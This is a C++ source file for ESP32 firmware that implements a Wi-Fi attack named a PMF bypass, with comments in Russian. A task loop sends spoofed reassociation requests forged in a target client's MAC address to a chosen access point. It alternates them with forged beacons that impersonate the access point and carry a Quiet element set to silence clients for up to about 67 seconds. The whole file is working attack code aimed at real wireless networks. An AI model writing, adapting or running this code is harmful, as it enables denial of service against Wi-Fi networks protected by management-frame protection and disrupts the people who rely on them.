#include "PmfBypassManager.hpp"
#include <esp_wifi.h>
#include <esp_timer.h>
#include <cstring>
#include <algorithm>

using namespace std;

PmfBypassManager& PmfBypassManager::GetInstance()
{
    static PmfBypassManager instance;
    return instance;
}

void PmfBypassManager::Start(const MacAddress& apMac, string_view ssid, const MacAddress& clientMac, uint8_t channel,
                              uint16_t quietDurationTu)
{
    if (isActive_.load()) Stop();

    packetsSent_.store(0);
    targetAp_ = apMac;
    targetClient_ = clientMac;
    targetSsid_ = string(ssid);
    targetChannel_ = channel;
    quietDurationTu_ = quietDurationTu;

    isActive_.store(true);
    xTaskCreate(AttackTask, "PmfBypassTask", 3072, this, 2, &attackTaskHandle_);
}

void PmfBypassManager::Stop()
{
    if (!isActive_.load()) return;

    isActive_.store(false);

    if (attackTaskHandle_ != nullptr)
    {
        vTaskDelay(pdMS_TO_TICKS(50));
        if (attackTaskHandle_ != nullptr)
        {
            vTaskDelete(attackTaskHandle_);
            attackTaskHandle_ = nullptr;
        }
    }
}

// Reassociation Request: Frame Control + Duration + DA(AP) + SA(поддельный клиент) +
// BSSID(AP) + SeqCtrl, затем Capability(2) + Listen Interval(2) + Current AP
// Address(6) + SSID IE + Supported Rates IE. В отличие от обычного Association
// Request (см. PmkidManager), у Reassociation есть доп. поле Current AP Address.
void PmfBypassManager::SendSpoofedReassocRequest(const MacAddress& apMac, const MacAddress& clientMac)
{
    static uint16_t sequenceNumber = 0;

    uint8_t frame[256] __attribute__((aligned(4)));
    size_t offset = 0;

    uint8_t header[] = {
        0x20, 0x00,                         // Frame Control: Reassociation Request
        0x3A, 0x01,                         // Duration
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // DA = AP
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // SA = поддельный клиент
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // BSSID = AP
        0x00, 0x00                          // Sequence Control
    };

    memcpy(&header[4], apMac.addr, 6);
    memcpy(&header[10], clientMac.addr, 6);
    memcpy(&header[16], apMac.addr, 6);

    uint16_t seqControl = (sequenceNumber << 4);
    header[22] = seqControl & 0xFF;
    header[23] = (seqControl >> 8) & 0xFF;

    sequenceNumber++;
    if (sequenceNumber > 0xFFF) sequenceNumber = 0;

    memcpy(frame, header, sizeof(header));
    offset += sizeof(header);

    frame[offset++] = 0x11; // Capability Info: ESS + Privacy
    frame[offset++] = 0x00;
    frame[offset++] = 0x0A; // Listen Interval
    frame[offset++] = 0x00;

    memcpy(&frame[offset], apMac.addr, 6); // Current AP Address
    offset += 6;

    size_t ssidLen = min<size_t>(targetSsid_.length(), 32);
    frame[offset++] = 0x00;
    frame[offset++] = ssidLen;
    memcpy(&frame[offset], targetSsid_.data(), ssidLen);
    offset += ssidLen;

    uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C};
    memcpy(&frame[offset], rates, sizeof(rates));
    offset += sizeof(rates);

    esp_wifi_80211_tx(WIFI_IF_STA, frame, offset, false);
    packetsSent_.fetch_add(1);
}

// Beacon, выдающий себя за целевую AP (тот же SSID/BSSID), с добавленным
// элементом Quiet (ID 40): Count(1) + Period(1) + Duration(2) + Offset(2).
// Duration берётся из quietDurationTu_ (по умолчанию 0xFFFF - максимум,
// ~65535 TU, ~67 секунд "тишины"; хост может задать меньшее значение).
void PmfBypassManager::SendQuietBeacon(const MacAddress& apMac, string_view ssid, uint8_t channel)
{
    size_t ssidLen = min<size_t>(ssid.length(), 32);
    if (ssidLen == 0) return;

    static uint16_t sequenceNumber = 0;

    uint8_t frame[160] = {
        0x80, 0x00,
        0x00, 0x00,
        0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x64, 0x00,
        0x11, 0x00
    };

    memcpy(&frame[10], apMac.addr, 6);
    memcpy(&frame[16], apMac.addr, 6);

    uint16_t seqControl = (sequenceNumber << 4);
    frame[22] = seqControl & 0xFF;
    frame[23] = (seqControl >> 8) & 0xFF;

    sequenceNumber++;
    if (sequenceNumber > 0xFFF) sequenceNumber = 0;

    uint64_t timestamp = esp_timer_get_time();
    memcpy(&frame[24], &timestamp, 8);

    size_t offset = 36;

    frame[offset++] = 0x00;
    frame[offset++] = ssidLen;
    memcpy(&frame[offset], ssid.data(), ssidLen);
    offset += ssidLen;

    uint8_t rates[] = {0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C};
    memcpy(&frame[offset], rates, sizeof(rates));
    offset += sizeof(rates);

    frame[offset++] = 0x03;
    frame[offset++] = 0x01;
    frame[offset++] = channel;

    uint8_t quietTag[] = {0x28, 0x06, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00};
    quietTag[4] = quietDurationTu_ & 0xFF;
    quietTag[5] = (quietDurationTu_ >> 8) & 0xFF;
    memcpy(&frame[offset], quietTag, sizeof(quietTag));
    offset += sizeof(quietTag);

    esp_wifi_80211_tx(WIFI_IF_STA, frame, offset, true);
    packetsSent_.fetch_add(1);
}

void PmfBypassManager::AttackTask(void* arg)
{
    PmfBypassManager* manager = static_cast<PmfBypassManager*>(arg);
    esp_wifi_set_channel(manager->targetChannel_, WIFI_SECOND_CHAN_NONE);

    while (manager->isActive_.load())
    {
        manager->SendSpoofedReassocRequest(manager->targetAp_, manager->targetClient_);
        vTaskDelay(pdMS_TO_TICKS(50));

        manager->SendQuietBeacon(manager->targetAp_, manager->targetSsid_, manager->targetChannel_);
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    manager->attackTaskHandle_ = nullptr;
    vTaskDelete(nullptr);
}
